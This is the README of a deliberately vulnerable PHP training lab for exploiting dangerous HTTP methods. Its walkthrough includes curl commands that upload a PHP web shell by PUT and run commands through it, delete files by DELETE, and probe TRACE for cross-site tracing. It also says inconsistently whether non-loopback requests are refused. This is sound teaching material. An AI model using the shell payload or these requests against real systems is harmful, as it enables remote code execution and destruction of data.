# NullTack — Dangerous HTTP Methods Lab

**Hack to Learn. Learn to Defend.**

A deliberately vulnerable PHP target for practising HTTP method exploitation on your own XAMPP
instance. Companion to the NullTack article *Exploiting Dangerous HTTP Methods in Web Applications*.

> **Authorised use only.** This app is insecure on purpose. Run it on `localhost` only.
> The endpoint refuses any request that does not come from `127.0.0.1` / `::1`. Never expose it.

---

## Install (XAMPP)

1. Copy the whole `nulltack-http-methods-lab` folder into XAMPP's web root:
   - Windows: `C:\xampp\htdocs\`
   - macOS: `/Applications/XAMPP/htdocs/`
   - Linux: `/opt/lampp/htdocs/`
2. Start **Apache** from the XAMPP control panel.
3. Open `http://localhost/nulltack-http-methods-lab/`.

No database is needed. PHP 7.4+ or 8.x.

If `.htaccess` is ignored, enable `AllowOverride All` for `htdocs` in `httpd.conf`, or rely on the
built-in application-level handling in `api.php` (it works without `.htaccess`).

---

## Layout

| Path | Role |
|---|---|
| `index.php` | Branded dashboard, enabled-method table, and the six graded tasks |
| `api.php` | **Vulnerable** endpoint — PUT/DELETE/OPTIONS/TRACE/POST/GET |
| `uploads/` | Sandbox where PUT/POST write (web shells land here) |
| `reset.php` | Clears `/uploads` to re-run the lab clean |
| `hardened/` | The fixed build + the exact Apache/Nginx config that closes each hole |
| `.htaccess` | The insecure config students exploit |

---

## Using Burp Suite

The target answers loopback **and** private LAN/VM addresses (`10.x`, `172.16–31.x`,
`192.168.x`), so you can proxy through Burp whether the app runs on `localhost` or in a VM.
Public addresses are refused — the app never leaves your lab.

1. Proxy your browser (or `curl -x http://127.0.0.1:8080`) through Burp at `127.0.0.1:8080`.
2. Add `http://<TARGET_IP>/nulltack-http-methods-lab/` to **Target → Scope**.
3. Intercept a normal `GET`, then **right-click → Change request method** to switch it to
   PUT / DELETE / OPTIONS / TRACE.
4. Send to **Repeater** (`Ctrl+R`) to edit the body and resource name and replay.

Name the resource either way — pick whichever is easier to edit in Repeater:

- Path form: `PUT /nulltack-http-methods-lab/api.php/shell.php`
- Query form: `PUT /nulltack-http-methods-lab/api.php?r=shell.php` (use this if XAMPP ignores `AcceptPathInfo`)

---

## Quick walkthrough

```bash
# 1. Enumerate
curl -i -X OPTIONS http://localhost/nulltack-http-methods-lab/api.php/test

# 2. PUT a web shell, then run a command
curl -i -X PUT --data '<?php echo shell_exec($_GET["c"]); ?>' \
  http://localhost/nulltack-http-methods-lab/api.php/shell.php
curl "http://localhost/nulltack-http-methods-lab/uploads/shell.php?c=whoami"

# 3. DELETE a resource
curl -i -X PUT --data 'victim' http://localhost/nulltack-http-methods-lab/api.php/report.txt
curl -i -X DELETE http://localhost/nulltack-http-methods-lab/api.php/report.txt

# 4. TRACE / XST
curl -i -X TRACE -H "X-Secret: nulltack-xst" http://localhost/nulltack-http-methods-lab/api.php/

# 5. Reset
curl http://localhost/nulltack-http-methods-lab/reset.php
```

Then repeat 2–4 against `hardened/index.php` and watch them fail with `405`.

---

## Scoring (out of 100)

| Task | Points |
|---|---|
| 1 — Enumerate methods | 15 |
| 2 — PUT web shell + RCE | 30 |
| 3 — DELETE a resource | 20 |
| 4 — TRACE / XST | 15 |
| 5 — Reason about CONNECT | 10 |
| 6 — Harden it | 10 |
| **Total** | **100** |

---

© 2026 NullTack — nulltack.com · For authorised use only
